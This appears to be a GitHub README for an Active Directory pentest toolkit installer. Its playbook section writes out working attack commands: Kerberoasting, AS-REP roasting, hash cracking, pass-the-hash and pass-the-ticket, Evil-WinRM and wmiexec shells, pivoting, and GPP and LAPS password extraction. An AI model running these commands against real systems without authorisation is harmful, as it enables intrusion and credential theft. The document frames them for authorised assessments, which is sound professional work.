# setup-ad-tools

Set up a consistent Active Directory assessment toolkit on a workstation, from one
platform-specific command. The installer handles system packages, isolated Python and Ruby
environments, Go binaries, command shortcuts, and downloads of Windows tools and PowerShell
scripts.

It is a setup script, not an automated attack or vulnerability scanner. It does not ask for
domain credentials, test AD targets, or execute the Windows binaries it downloads. **Use the
installed tools only against systems you are explicitly authorised to test.**

## Supported operating systems

There are exactly four installation entry points, one per platform. There is no shared
bootstrap to run first — each script is self-contained and run directly.

| Platform | Script | Package manager | Status |
|---|---|---|---|
| Arch Linux (and Arch-based) | `install-arch.sh` | pacman | **Tested** on Arch x86_64: offline test suite and a full dry run |
| Debian / Ubuntu (and Kali) | `install-debian.sh` | apt | Implemented; shell-linted and run in CI on Ubuntu; a full install is not independently verified |
| macOS | `install-macos.sh` | Homebrew | Statically written and shell-linted; **not executed on macOS** |
| Windows | `install-windows.ps1` | winget | Statically written; parse- and analyser-checked in CI; **not executed on Windows** |

A successful run means the listed tools installed and their version/help checks passed. It does
**not** prove any tool will work against a live AD environment. Architecture detection does not
guarantee that every upstream project publishes a matching binary (see the matrix below).

## Installation

Clone the repository, review the script for your platform, then run it. Keep the `lib/`
directory beside the script; the Unix scripts source `lib/common.sh` and use `lib/assets.py`.

```bash
git clone https://github.com/f4zzie/setup-ad-tools.git
cd setup-ad-tools
```

**Arch Linux**

```bash
./install-arch.sh            # review first; --help lists the options
```

**Debian / Ubuntu / Kali**

```bash
./install-debian.sh
```

**macOS** (Homebrew must already be installed)

```bash
./install-macos.sh
```

**Windows** (PowerShell 5.1+ or PowerShell 7+, in a normal user session)

```powershell
# Review the script, then allow it to run for this session only:
powershell -ExecutionPolicy Bypass -File .\install-windows.ps1
```

Each script asks for confirmation before starting (skip it with `--yes` / `-Yes`). On Linux and
macOS, enter your `sudo` password only at the local prompt — never in a source file, a
configuration file, or a GitHub issue. On Windows the script prefers per-user installs and does
not require an administrator session.

When a run finishes, open a new terminal or load the updated command paths:

```bash
. "$HOME/.config/ad-tools/path.sh"      # Linux and macOS
```

Downloaded Windows executables and PowerShell scripts remain files for use on a Windows host.
On Linux and macOS, downloading them does not make them local applications.

## Tool compatibility matrix

How each tool is delivered per platform:

- **native** — installed and runnable on this OS.
- **staged** — downloaded for transfer to a Windows host; **not runnable** on Linux/macOS.
- **—** — not provided here; use the noted alternative.

| Tool | Kind | Arch / Debian | macOS | Windows |
|---|---|---|---|---|
| NetExec (`nxc`) | Python (pipx) | native | native | native |
| Impacket | Python (pipx) | native | native | native |
| Certipy | Python (pipx) | native | native | native |
| bloodyAD | Python (pipx) | native | native | native |
| BloodHound collector (`bloodhound-python`) | Python (pipx) | native | native | native |
| ldapdomaindump · pywerview · ldeep · DonPAPI · smbmap · Coercer · mitm6 · ACLPwn · ADExplorerSnapshot | Python (pipx) | native | native | native (mitm6 needs Npcap) |
| Evil-WinRM | Ruby gem | native | native | native |
| Kerbrute | Go binary | native | native¹ | native |
| Chisel · Ligolo-ng (proxy) | Go binary | native | native | native |
| smbclient · rpcclient | System (Samba) | native | native | — (native Windows SMB / `nxc`) |
| ldapsearch | System (OpenLDAP) | native | native² | — (use `nxc ldap` / native) |
| hashcat · John · ProxyChains | System package | native | native | — |
| enum4linux-ng · windapsearch · gMSADumper · targetedKerberoast · pyGPOAbuse · PlumHound · dnschef · Responder · ADRecon | Source checkout + venv | native | native³ | — |
| SharpHound · Rubeus · GhostPack · Certify (SharpCollection) | Windows `.exe` | staged | staged | native |
| mimikatz · LaZagne · PsExec · AdFind · Inveigh · PrintSpoofer · GodPotato · Juicy/Rogue/RemotePotato · SweetPotato | Windows `.exe` | staged | staged | native⁴ |
| PowerView · PowerUp · Inveigh.ps1 · DomainPasswordSpray | PowerShell `.ps1` | staged | staged | native |
| BloodHound GUI + Neo4j | Separate infrastructure | — | — | — |

¹ Kerbrute publishes no ARM build; Apple-Silicon macOS uses the amd64 asset under Rosetta 2.
² On macOS `ldapsearch` is keg-only; use the OpenLDAP keg path if it is not on `PATH`.
³ Responder is Linux-oriented; its poisoning features are limited on macOS.
⁴ Microsoft Defender quarantines several of these by design. The Windows script warns and does
not alter antivirus settings or add exclusions — that decision is left to you.

CrackMapExec is intentionally omitted in favour of the maintained NetExec (`nxc`). The
**BloodHound GUI and Neo4j are not deployed** by any of these scripts; only the collectors are
installed. Stand those up separately to analyse the collected data.

## Options

All four scripts accept the same options (Unix uses `--flag`, Windows uses `-Flag`):

| Unix | Windows | Effect |
|---|---|---|
| `-y`, `--yes` | `-Yes` | Do not ask for confirmation before starting. |
| `--skip-system` | `-SkipSystem` | Do not touch system packages (on Arch this skips `pacman -Syu`). |
| `--require-checksums` | `-RequireChecksums` | Refuse any binary or archive without a published SHA-256; it is skipped and reported as failed. |
| `--dry-run` | `-DryRun` | Print what would happen and change nothing — no installs, downloads, or PATH edits. |
| `--phase=NAME` | `-Phase NAME` | Run a single phase (default `all`). |
| `-h`, `--help` | `-Help` | Show usage. |

Phases: `all`, `system`, `python`, `ruby`, `standalone`, `repos`, `windows`, `powershell`,
`verify`. The `verify` phase only checks that commands exist; it does not test AD behaviour.

Environment variables:

```bash
AD_DIR="$HOME/AD" ./install-arch.sh --yes          # choose another destination
AD_PYTHON=/path/to/python3.12 ./install-arch.sh    # select the Python interpreter
REQUIRE_CHECKSUMS=1 ./install-debian.sh --yes      # same as --require-checksums
```

The default destination is `~/Desktop/AD` (`%USERPROFILE%\Desktop\AD` on Windows), holding
`bin/`, `scripts/`, `tools/`, and `logs/`. Existing contents are never deleted. `--yes` skips the
installer confirmation, not `sudo`/elevation. Do not put passwords in the script, configuration,
or repository.

## Verifying an installation

Re-run only the verification phase, which reports `OK`/`FAIL` for each expected command:

```bash
./install-arch.sh --yes --skip-system --phase=verify
```

Or load the paths and check a command yourself:

```bash
. "$HOME/.config/ad-tools/path.sh"
nxc --version
certipy --help
```

Each run writes a log directory, printed at the end: `$AD_DIR/logs/<timestamp>-<pid>/`.

- `results.tsv` — every task and its `OK`/`FAIL`/`SKIP`/`PLAN` outcome and log path.
- `sources.tsv` — source URLs, recorded hashes, and checkout commits.
- `artifacts.sha256` — hashes of the final staged Windows and PowerShell artifacts.
- per-task `.log` files and `runtimes.log`.

Review your own logs for private paths or sensitive data before sharing them. Logs and
downloaded tools are excluded from this repository by `.gitignore`.

## Updating

The scripts are idempotent and safe to re-run. Existing pipx environments and source checkouts
are kept as they are; re-running mainly re-verifies them and fills in anything missing. Use
`--skip-system` to avoid another system upgrade.

- Python tools: `pipx upgrade-all` (or `pipx upgrade <name>`).
- Ruby: `gem update evil-winrm`.
- Source-checkout tools: `git -C "$AD_DIR/tools/<name>" pull`, then re-run `--phase=repos`.
- Go binaries and Windows/PowerShell artifacts: delete the file under `$AD_DIR` (or
  `~/.local/bin`) and re-run the relevant phase to fetch the pinned version again.

This is not a locked or reproducible build; upstream requirements can change between runs.

## Uninstalling

There is no uninstaller. To remove what was installed:

```bash
rm -rf "$AD_DIR"                                   # staged tools, checkouts, logs
rm -rf "$HOME/.config/ad-tools"                    # PATH helper
# Remove the pipx tools you no longer want:
pipx uninstall netexec   # ...and the others listed by: pipx list
gem uninstall evil-winrm
# Remove launchers and standalone binaries placed in ~/.local/bin, then delete the
# "path.sh" source line from ~/.bashrc, ~/.zshrc and ~/.profile. Each file was backed
# up as <file>.ad-tools.<epoch>.bak before it was edited.
```

On Windows, remove `%AD_DIR%`, the pipx tools (`pipx uninstall ...`), and the `setup-ad-tools`
entries from your user `PATH`.

## Troubleshooting the installer

Operational problems during an assessment (DNS, Kerberos clock skew, LDAP binds, SMB
authentication) are covered in the field manual, linked below. Installation problems:

- **A command is not found after installing.** Open a new shell, or run
  `. "$HOME/.config/ad-tools/path.sh"`. Confirm `~/.local/bin` and the Ruby user gem bin are on
  `PATH`. On Windows, start a new terminal so the updated user `PATH` is picked up.
- **Python dependency conflicts.** Each Python CLI is isolated with pipx and each
  repository tool has its own virtualenv, so conflicts are contained. If one tool fails, read its
  log in the run's log directory and re-run just that phase with `--skip-system`.
- **A download is skipped as unverified.** With `--require-checksums`, assets without a published
  SHA-256 (for example Sysinternals PSTools, AdFind, and some release assets) are refused by
  design. Drop the flag to download them with a recorded local hash instead.
- **GitHub API rate limiting.** The release logic falls back to explicit release filenames when
  the API is unavailable, so a rate-limited run still proceeds for pinned tools.
- **Unsupported architecture.** The scripts handle `amd64` and `arm64` (and `armv7` on Linux).
  Some upstreams publish no ARM build — Kerbrute, for one — and those tasks will fail or fall back
  to amd64; the run reports this rather than inventing a binary.
- **Tool version differences.** Versions come from upstream at install time and are not pinned to
  a lockfile; a tool's behaviour or flags may differ from any example here.
- **Wrong platform.** Each script refuses to run on a platform it does not target and names the
  correct script to use.

## Download safety

Downloads use HTTPS. Published release digests are verified when available; otherwise a local
hash is recorded without claiming upstream authenticity, or the download is skipped entirely under
`--require-checksums`. Raw GitHub downloads resolve a branch to a specific commit. Archive
extraction rejects path traversal, absolute paths, and links, and downloaded Windows executables
are checked for the `MZ` header. These checks do not establish that upstream code or binaries are
safe; third-party compiled collections are not independently audited by this project.

## Tests

Run the offline tests and shell lint without installing anything:

```bash
python3 test-setup-ad-tools.py
shellcheck -x install-arch.sh install-debian.sh install-macos.sh lib/common.sh
```

The suite stubs the network and package managers: it covers shell syntax for all four shell
files, side-effect-free help, OS and architecture detection, dry-run behaviour, task-failure
handling, download preservation, GitHub API fallback, checksum enforcement, safe archive
handling, script validation, and launchers. CI additionally parse-checks and runs
PSScriptAnalyzer against `install-windows.ps1`, and runs ShellCheck, on every push.

Passing the tests does not establish cross-distribution compatibility or live AD functionality.

## In the field — an authorised AD assessment playbook

This section turns the installed toolkit into a working methodology for an **authorised**
internal Active Directory assessment. It is a concise operator's playbook, not a copy of the
field manual: each stage links to the detailed article on the author's
[field manual](https://f4zzie.dev/notes/field-manual/). Techniques are adapted to what this
project **actually installs**; nothing here assumes a capability the installer does not provide.

> **Authorised testing only.** Use these techniques only within an explicitly signed scope. A
> reachable network range does not authorise every technique, a trusted external forest, or a
> production account change. Confirm, separately, permission for account changes, password
> spraying, coercion/relay, credential collection, CA edits, and trust traversal — and agree the
> cleanup owner and the abort conditions — before you touch anything.

### How tools are referenced here

- **installed** — set up and runnable on your Linux/macOS attack host by this project.
- **staged** — a Windows `.exe` or `.ps1` this project *downloads* under `$AD_DIR`; it runs on a
  **Windows** host (natively, or installed there by `install-windows.ps1`), **not** on Linux/macOS.
- **external** — not installed by this project; you must provide it. The **BloodHound GUI and
  Neo4j are external** — this project installs only collectors, never the server.

Placeholder variables used below (never put real credentials in commands or notes):

```bash
DOMAIN=corp.example          # AD DNS domain
DC_IP=192.0.2.10             # a domain controller's IP
DC_HOST=dc01.corp.example    # a DC's FQDN (needed for LDAPS/Kerberos)
BASE_DN='DC=corp,DC=example' # LDAP base, from the DC's defaultNamingContext
TARGET_IP=192.0.2.50         # a member host under test
USER=assessor                # the authorised assessment account
AD_DIR=~/engagements/corp    # YOUR evidence directory for this engagement
read -rsp 'Assessment password: ' PASS; echo   # prompt, don't hard-code PASS
```

Shell variables keep secrets out of copy-pasted examples, but they do **not** hide expanded
arguments from process inspection; prefer a tool's prompt (`ldapsearch -W`) or Kerberos option
where available, and work from a protected workstation.

### Progression

**Preparation → Discovery → Enumeration → Attack-path analysis → Validation → Lateral movement → Evidence → Reporting.** Collect early with any account; prove the smallest authorised result that demonstrates the risk, then stop.

### Tool selection at a glance

| Task | Use (installed unless noted) |
|---|---|
| Multi-protocol enum / credential validation | NetExec (`nxc`) |
| Kerberos roasting, secrets, DCSync, remote exec | Impacket (`GetUserSPNs.py`, `GetNPUsers.py`, `secretsdump.py`, `psexec.py`, `wmiexec.py`) |
| Username/password validation over Kerberos | Kerbrute |
| Null/anonymous SMB & RPC inventory | enum4linux-ng, `smbclient`, `rpcclient` |
| LDAP queries | `ldapsearch`, ldeep, windapsearch |
| Directory graph collection (Linux) | `bloodhound-python` (legacy collector — see note) |
| ACL / writable-object discovery | bloodyAD, (Windows: PowerView — staged) |
| AD CS assessment | Certipy |
| Shares & interesting files | smbmap |
| Password recovery (offline) | Hashcat, John |
| Remote shell (WinRM) | Evil-WinRM |
| Pivoting / tunnelling | Chisel, Ligolo-ng (proxy) |
| Coercion / poisoning | Coercer, Responder, mitm6 |
| Situational awareness / roasting on Windows | PowerView, Rubeus (**staged** `.ps1`/`.exe`) |
| Path visualisation | BloodHound GUI + Neo4j (**external**) |

### A. Engagement preparation

- **Objective.** Fix scope, identity, and evidence handling before any traffic.
- **Steps.** Confirm in-scope domains/IPs and excluded hosts and the time window; record whether
  your starting identity is local, domain, computer, or service-account based; agree the success
  operation and abort conditions. Prepare the attack host and **verify the toolkit**:
  ```bash
  ./install-arch.sh --yes --skip-system --phase=verify   # OK/FAIL per command
  . "$HOME/.config/ad-tools/path.sh"
  nxc --version; certipy --help
  ```
- **Evidence directory & naming.** Keep an engagement directory *separate* from the toolkit, with
  a consistent, greppable convention:
  ```bash
  mkdir -p "$AD_DIR"/{scans,loot,bloodhound,creds,notes}
  # suggested file names: <stage>-<target>-<tool>-<UTCstamp>.<ext>
  #   e.g. scans/dc01-nxc-smb-20261225T1430Z.txt
  ```
  Keep credentials, tickets, and collector archives in `$AD_DIR/creds` (or `loot`) with tight
  permissions, and reference them — never paste their values — in notes and the report.
- **Common mistakes.** Treating a successful install as proof a tool works against live AD; it is
  not. Re-verify against the target early.
- **Reference.** [AD compromise procedure — Phase 0](https://f4zzie.dev/notes/field-manual/06-procedures/active-directory-compromise/)

### B. Initial discovery

- **Objective.** Find the DCs and the AD surface, and establish the collection context.
- **When.** First contact with the network, before authentication.
- **Prerequisites.** Routable access to the target segment; the domain DNS server (usually a DC).
- **Tools.** `ldapsearch`, `nxc`, `smbclient`, `rpcclient` (installed); `dig`/`nslookup` (standard OS resolver tools, not installed by this project) and `nmap` (external).
- **Commands.**
  ```bash
  dig @"$DC_IP" +short SRV "_ldap._tcp.dc._msdcs.$DOMAIN"    # locate DCs
  dig @"$DC_IP" +short SRV "_kerberos._tcp.$DOMAIN"
  ldapsearch -LLL -x -H "ldap://$DC_IP" -b '' -s base \
    defaultNamingContext configurationNamingContext dnsHostName currentTime
  nxc smb "$DC_IP"                                           # host/domain/SMB signing banner
  date -u                                                    # compare with the DC's currentTime
  ```
- **Expected output & interpretation.** SRV answers give DC FQDNs; RootDSE gives the real
  `BASE_DN` (`defaultNamingContext`) and `currentTime`. `nxc smb` prints the hostname, domain, OS,
  and whether SMB signing is required (relay-relevant). Ports that matter: 53, 88, 135, 139/445,
  389/636, 464, 3268/3269, 5985/5986.
- **What to investigate next.** Move to unauthenticated enumeration against the DC and any
  in-scope member hosts.
- **Common mistakes.** Relying on a `/etc/hosts` entry (it supplies no SRV records); ignoring
  clock skew — more than ~5 minutes breaks Kerberos and looks like auth failure.
- **Evidence.** Save each command and output to `scans/` with the UTC timestamp.
- **Reference.** [AD enumeration — DNS, RootDSE, time](https://f4zzie.dev/notes/field-manual/01-information-gathering/active-directory-enumeration/)

### C. Unauthenticated enumeration

- **Objective.** Extract what the domain exposes without credentials.
- **When.** Before you have any valid account.
- **Prerequisites.** Reachability to 445/135/389/88 on the DC.
- **Tools.** enum4linux-ng, `nxc`, `rpcclient` (installed); Kerbrute (installed).
- **Commands.**
  ```bash
  enum4linux-ng -A "$DC_IP"
  nxc smb "$DC_IP" -u '' -p '' --shares --users --rid-brute 10000   # null session / RID cycling
  rpcclient -U '' -N "$DC_IP" -c 'enumdomusers;querydominfo;getdompwinfo'
  kerbrute userenum --dc "$DC_IP" -d "$DOMAIN" candidates.txt -t 1   # Kerberos user enum
  ```
- **Expected output & interpretation.** Names, SIDs, share lists, and the default password policy
  *if* the interface permits it. For Kerbrute, `KDC_ERR_PREAUTH_REQUIRED` is the usual
  "user exists" signal; `KDC_ERR_C_PRINCIPAL_UNKNOWN` means no such principal; a failed
  preauth is **not** a successful login.
- **Limitations & false negatives.** Null sessions and anonymous RID lookups are increasingly
  restricted. **"Access denied" bounds that interface — it does not prove there are no users or
  shares.** Do not immediately widen the RID range or swap in a huge username list; Kerberos user
  enumeration often still works when SMB null sessions do not.
- **What to investigate next.** Build a `candidates.txt` from observed naming conventions for
  roasting/validation; look for a first credential (see F).
- **Common mistakes.** Treating "no null session" as "no enumeration possible".
- **Evidence.** Keep generated, confirmed, and excluded username lists as separate files.
- **Reference.** [AD enumeration — unauthenticated](https://f4zzie.dev/notes/field-manual/01-information-gathering/active-directory-enumeration/)

### D. Authenticated enumeration

- **Objective.** With one valid credential, inventory users, groups, computers, shares, policy,
  and access — preferring reads over repeated logons.
- **When.** After a single credential is validated once.
- **Prerequisites.** A working `USER`/`PASS` (validate once with `nxc smb`), `DC_HOST` for LDAPS.
- **Tools.** `nxc`, `ldapsearch`, smbmap, ldeep, bloodyAD (installed); PowerView (**staged**, Windows).
- **Commands.**
  ```bash
  nxc smb "$DC_IP" -u "$USER" -p "$PASS" -d "$DOMAIN" --users --groups --shares --pass-pol
  nxc ldap "$DC_IP" -u "$USER" -p "$PASS" -d "$DOMAIN" --computers --find-delegation
  nxc smb "$DC_IP" -u "$USER" -p "$PASS" -d "$DOMAIN" -M gpp_password   # GPP cpassword in SYSVOL
  smbmap -H "$TARGET_IP" -u "$USER" -p "$PASS" -d "$DOMAIN"             # share permissions
  # Paged LDAP; -W prompts for the password instead of exposing it:
  ldapsearch -LLL -x -H "ldaps://$DC_HOST" -D "$USER@$DOMAIN" -W -E pr=1000/noprompt \
    -b "$BASE_DN" "(&(objectCategory=person)(objectClass=user)(servicePrincipalName=*))" \
    sAMAccountName servicePrincipalName
  bloodyAD -u "$USER" -p "$PASS" -d "$DOMAIN" --host "$DC_IP" get writable --detail  # writable objects
  ```
- **Expected output & interpretation.** User/group/computer inventories, share ACLs, the password
  policy, delegation flags, and objects you can write. Local-admin/LAPS: `nxc smb <hosts> -u USER
  -p PASS --local-auth` and the `-M laps` module reveal admin access and readable LAPS passwords
  where your rights allow. Paging matters — a server size limit is not a complete inventory.
- **What to investigate next.** Feed users/groups/computers/ACLs into attack-path analysis (E);
  note Kerberoastable (`servicePrincipalName=*`) and AS-REP-roastable
  (`userAccountControl:...:=4194304`) accounts for F.
- **Common mistakes.** Reading the default policy and ignoring **fine-grained** policies (a target
  account may have a different lockout threshold); ignoring `description`/`info` fields; forgetting
  the Global Catalog (3268) for cross-domain objects.
- **Evidence.** Record collector coverage and any failed interface; **do not describe partial data
  as complete.**
- **Reference.** [AD enumeration — authenticated](https://f4zzie.dev/notes/field-manual/01-information-gathering/active-directory-enumeration/) ·
  [NetExec toolkit](https://f4zzie.dev/notes/field-manual/07-toolkit/)

### E. Attack-path analysis

- **Objective.** Turn the inventory into a validated path to the agreed objective.
- **When.** Once you can authenticate and read the directory.
- **Prerequisites.** A valid account; a BloodHound instance to analyse the graph.
- **Tools.** `bloodhound-python` (installed — **legacy** collector), Certipy (installed), bloodyAD
  (installed); SharpHound, PowerView, Rubeus (**staged**, Windows); **BloodHound GUI + Neo4j
  (external)**.
- **Collector / server note (read this).** This project installs the **legacy**
  `bloodhound-python` collector and does **not** install the BloodHound GUI or Neo4j. Current
  BloodHound **Community Edition** expects the CE collector (`bloodhound-ce-python`, from
  `pipx install bloodhound-ce`) and a CE-compatible SharpHound. **Match the collector to the
  edition of the BloodHound you stand up separately**, or the import will not line up.
- **Commands.**
  ```bash
  # Directory-only collection (legacy collector installed here):
  bloodhound-python -u "$USER" -p "$PASS" -d "$DOMAIN" -ns "$DC_IP" -dc "$DC_HOST" -c DCOnly --zip
  certipy find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip "$DC_IP" -stdout   # AD CS inventory
  ```
  On a Windows host (staged tools): `.\SharpHound.exe -c DCOnly` and, with PowerView,
  `Get-DomainTrust` / `Get-DomainObjectAcl -ResolveGUIDs`.
- **Expected output & interpretation.** Import the archive into your own BloodHound and prioritise:
  shortest path to Domain Admin, Kerberoastable/AS-REP users, unconstrained-delegation hosts,
  DCSync rights, and ACL edges (`GenericAll`, `WriteDACL`, `WriteOwner`, `ForceChangePassword`,
  `AddMember`). For AD CS, record CA name **and** DNS host, templates, enrolment rights, EKUs, SAN
  control, and SID-mapping behaviour; an ESC label is a *candidate condition*, not proof.
- **Validate before you believe it.** Treat every edge as a hypothesis. Re-read the exact target
  object/right with a current directory query (`bloodyAD`/`ldapsearch`) before acting; session
  edges are point-in-time, and a shortest graph path is not always the lowest-impact one.
- **What to investigate next.** Pick one path with a current principal, a reachable service, the
  required right, and a success oracle; move to credential work (F) or lateral movement (H).
- **Common mistakes.** Collecting only as Domain Admin (collect early); mapping ACLs but never to
  *your* principal; assuming a Python `DCOnly` collection has every SharpHound/GPO edge.
- **Evidence.** Save the collector archive, its version/time/account, and BloodHound path
  screenshots under `bloodhound/`.
- **Reference.** [AD enumeration — BloodHound, ACLs, AD CS, trusts](https://f4zzie.dev/notes/field-manual/01-information-gathering/active-directory-enumeration/) ·
  [Delegation, ACLs, trusts](https://f4zzie.dev/notes/field-manual/03-exploitation/active-directory-delegation-and-acl/) ·
  [AD CS exploitation](https://f4zzie.dev/notes/field-manual/03-exploitation/adcs-exploitation/) ·
  [AD compromise — map the path](https://f4zzie.dev/notes/field-manual/06-procedures/active-directory-compromise/)

### F. Credential security assessment

- **Objective.** Demonstrate credential-exposure risk (roasting, policy-weak passwords, reuse)
  with the least intrusive proof.
- **When.** After you have one account and a read of the **effective** password policy.
- **Prerequisites.** Confirmed lockout threshold/window for the *target* accounts; approval to test.
- **Tools.** Impacket (installed), Hashcat/John (installed), `nxc` (installed), targetedKerberoast
  (installed, source checkout); Rubeus (**staged**, Windows); DomainPasswordSpray.ps1 (**staged**).

  > **Account-lockout warning.** Spraying and repeated auth can lock accounts and disrupt the
  > business. Learn the **effective** (including fine-grained) policy first, agree the attempt
  > window and exclusions, keep one attempt per account per window, and never spray blind against
  > the default policy.

- **Commands.**
  ```bash
  # Targeted Kerberoast / AS-REP roast (offline-crackable material, low noise):
  GetUserSPNs.py "$DOMAIN/$USER:$PASS" -dc-ip "$DC_IP" -request-user "$SPN_USER" -outputfile kerb.txt
  GetNPUsers.py "$DOMAIN/" -usersfile eligible-users.txt -dc-ip "$DC_IP" -no-pass \
    -format hashcat -outputfile asrep.txt
  hashcat -m 13100 kerb.txt wordlist   # 18200 for AS-REP; crack OFFLINE
  # Validate a recovered credential ONCE, then stop:
  nxc smb "$TARGET_IP" -u "$RECOVERED_USER" -p "$RECOVERED_PASS" -d "$DOMAIN"
  ```
  (`GetUserSPNs.py` etc. are also exposed as `impacket-GetUserSPNs`.)
- **Expected output & interpretation.** `$krb5tgs$`/`$krb5asrep$` hashes to crack offline;
  cracking proves a weak password. Distinguish *authentication* from *authorisation* and from
  *local administration* when you validate.
- **Hash & ticket handling.** Keep hashes, tickets (`.ccache`/`.kirbi`), and recovered passwords
  in `$AD_DIR/creds` with tight permissions; reference them in notes, never paste values. Treat
  full NTDS/LSASS/DCSync dumps as separate, high-impact actions needing explicit approval — a
  targeted `secretsdump.py ... -just-dc-user <user>` proves replication risk without copying the
  whole database.
- **What to investigate next.** Use a validated credential for attack-path re-analysis (E) or
  lateral movement (H).
- **Common mistakes.** Spraying before reading the policy; cracking online; dumping every
  reachable host by default.
- **Reference.** [AD credential attacks](https://f4zzie.dev/notes/field-manual/03-exploitation/active-directory-credential-attacks/) ·
  [AD compromise — initial credentials](https://f4zzie.dev/notes/field-manual/06-procedures/active-directory-compromise/)

### G. Windows and AD tooling — practical use

Distinguish **where each runs**: Linux-native (installed here), a Windows `.exe` or a PowerShell
`.ps1` that this project only *stages* for a Windows host, or external infrastructure.

| Tool | Kind here | Practical use |
|---|---|---|
| **NetExec** (`nxc`) | installed (Python) | Multi-protocol (SMB/LDAP/WinRM/MSSQL) sweep, credential validation, `-M` modules (`gpp_password`, `laps`, `adcs`), spraying with care. |
| **Impacket** | installed (Python) | `GetUserSPNs.py`/`GetNPUsers.py` roasting, `secretsdump.py` (targeted DCSync), `psexec.py`/`wmiexec.py` exec, `ntlmrelayx.py` relay, `smbserver.py` transfer. |
| **BloodHound** | collector installed; **GUI+Neo4j external** | `bloodhound-python` collects the directory graph; you run the GUI/Neo4j separately to analyse it. Match collector to edition. |
| **Certipy** | installed (Python) | AD CS inventory (`find`), request/auth flows; `certipy auth -no-hash` for a first proof before any hash recovery. |
| **Kerbrute** | installed (Go) | Fast Kerberos username enumeration and single-shot password validation (policy-aware). |
| **bloodyAD** | installed (Python) | Read/measure writable objects and perform targeted, reversible directory edits during ACL abuse. |
| **Evil-WinRM** | installed (Ruby) | Interactive WinRM shell once you hold valid credentials/hash and 5985/5986 is reachable. |
| **PowerView** | **staged** `.ps1` | On-host situational awareness, ACL/trust/delegation queries when you have a Windows foothold. |
| **Rubeus** | **staged** `.exe` (GhostPack) | On-Windows Kerberos operations: roasting, ticket request/renew, S4U, pass-the-ticket. |
| **Chisel** | installed (Go) | TCP/SOCKS tunnelling to reach segmented networks through a pivot. |
| **Ligolo-ng** | installed (Go, **proxy** side) | Userland VPN-style pivoting; the proxy runs on your host, the agent on the compromised host. |

### H. Lateral movement

- **Objective.** Move to the next in-scope host using validated access, then re-enumerate from
  the new position.
- **When.** After you hold a credential, hash, or ticket with rights on a target.
- **Prerequisites.** The correct identity type (local vs domain vs service) and reachable ports
  (445 SMB, 135+dynamic WMI, 5985/5986 WinRM, 3389 RDP).
- **Tools.** Impacket (`psexec.py`/`wmiexec.py`/`smbexec.py`), Evil-WinRM, `nxc` (installed);
  Chisel, Ligolo-ng (installed) for pivoting.
- **Commands.**
  ```bash
  nxc smb "$TARGET_IP" -u "$USER" -p "$PASS" -d "$DOMAIN"             # where am I admin?
  nxc winrm "$TARGET_IP" -u "$USER" -p "$PASS" -d "$DOMAIN"           # WinRM reachable?
  evil-winrm -i "$TARGET_IP" -u "$USER" -p "$PASS"                    # interactive shell
  wmiexec.py "$DOMAIN/$USER:$PASS@$TARGET_IP"                         # or psexec.py / smbexec.py
  # Credential/ticket reuse (pass-the-hash / pass-the-ticket):
  nxc smb "$TARGET_IP" -u "$USER" -H "$NT_HASH" -d "$DOMAIN"
  export KRB5CCNAME=$AD_DIR/creds/user.ccache; nxc smb "$DC_HOST" -k --use-kcache
  # Pivot into a segmented network (agent on the compromised host, external):
  ligolo-proxy -selfcert                                             # then route the agent's subnet
  ```
- **Expected output & interpretation.** `(Pwn3d!)` from `nxc` means local admin on that host.
  A reused credential that authenticates is not necessarily authorised or an administrator —
  confirm the resulting context.
- **Host-to-host validation & segmentation.** Treat each hop as: source host → destination host,
  protocol, credential reference, and the access actually obtained. If a WinRM hop can't reach the
  DC with the same creds, suspect the **Kerberos double-hop**, not a bad password. Note where
  segmentation blocks a route — that is a finding.
- **Evidence & cleanup.** Record every move and identity. Remove any machine accounts, ACEs,
  services, scheduled tasks, or files you created; close assessment listeners/tunnels and logon
  sessions; leave real user caches and unrelated services intact. File deletion is **not**
  credential invalidation — coordinate credential/key remediation separately.
- **Common mistakes.** Dumping every newly reachable host by default; blaming credentials for a
  double-hop limitation.
- **Reference.** [Lateral movement](https://f4zzie.dev/notes/field-manual/05-lateral-movement/) ·
  [Pivoting and tunnelling](https://f4zzie.dev/notes/field-manual/05-lateral-movement/pivoting-and-tunneling/)

### I. Evidence and reporting

- Record the **exact command and its relevant output** for every finding — screenshots alone are
  not reproducible.
- For each step capture: UTC timestamp, source host, target host, and the **identity used**.
- Maintain a chain from **observation → validation → finding**: what you saw, the single proof
  operation that confirmed it, and the impact.
- Keep credentials, hashes, tickets, and collector archives in your protected `$AD_DIR` evidence
  store; reference them in the report, never reproduce their values.
- Document **impact and remediation** for each finding (for example: the ACE to remove, the
  template to lock down, the account to reset, the segmentation to add).
- Before sharing logs from this toolkit's own `logs/` directory, review them for private paths or
  sensitive data (see [Verifying an installation](#verifying-an-installation)).
- **Reference.** [AD compromise — evidence and cleanup](https://f4zzie.dev/notes/field-manual/06-procedures/active-directory-compromise/)

### J. Troubleshooting an assessment

Installer problems are under [Troubleshooting the installer](#troubleshooting-the-installer).
Operational problems during the assessment:

- **DNS resolution.** Query the domain DNS server directly (`dig @"$DC_IP" SRV …`); a hosts-file
  entry gives no SRV records. Point your resolver at the DC for the engagement, or pass `-ns`/
  `-dc-ip` explicitly to the tools.
- **Kerberos clock skew.** `KRB_AP_ERR_SKEW` means the clock differs from the DC by more than the
  tolerance (commonly 5 min). Sync *your* host's time (`date -u` vs the DC's `currentTime`); do
  not change the DC and do not mistake skew for a bad password.
- **LDAP binding.** For LDAPS, resolve the certificate's hostname (`DC_HOST`, not the IP) and
  trust the issuing CA; disabling TLS validation is not a fix for signing/channel-binding
  enforcement. Use `-W` to be prompted, and page large results (`-E pr=1000/noprompt`).
- **SMB authentication.** Distinguish `STATUS_LOGON_FAILURE` (wrong credential) from
  `STATUS_ACCESS_DENIED` (authenticated but unauthorised) and `STATUS_ACCOUNT_LOCKED_OUT` (stop
  immediately). Check whether the host wants `--local-auth` vs domain auth, and whether SMB
  signing blocks a relay.
- **Python dependency conflicts.** Each Python tool is isolated (pipx / a per-tool virtualenv), so
  conflicts are contained; if one misbehaves, re-run just its phase and read its log.
- **Missing commands / PATH.** Open a new shell or `. "$HOME/.config/ad-tools/path.sh"`; confirm
  `~/.local/bin` and the Ruby user gem bin are on `PATH`.
- **Unsupported architecture.** On ARM, Kerbrute has no native build and falls back to amd64; some
  staged binaries are x86-only. Run those on a matching host.
- **Tool version differences.** Flags change upstream (for example NetExec replaced
  `--trusted-for-delegation` with `--find-delegation`). Check `--help`/`-L` rather than trusting an
  older example, including the ones here.

## Notes

Downloaded third-party projects retain their respective licences and usage terms. This toolkit is
for authorised security testing and education only.
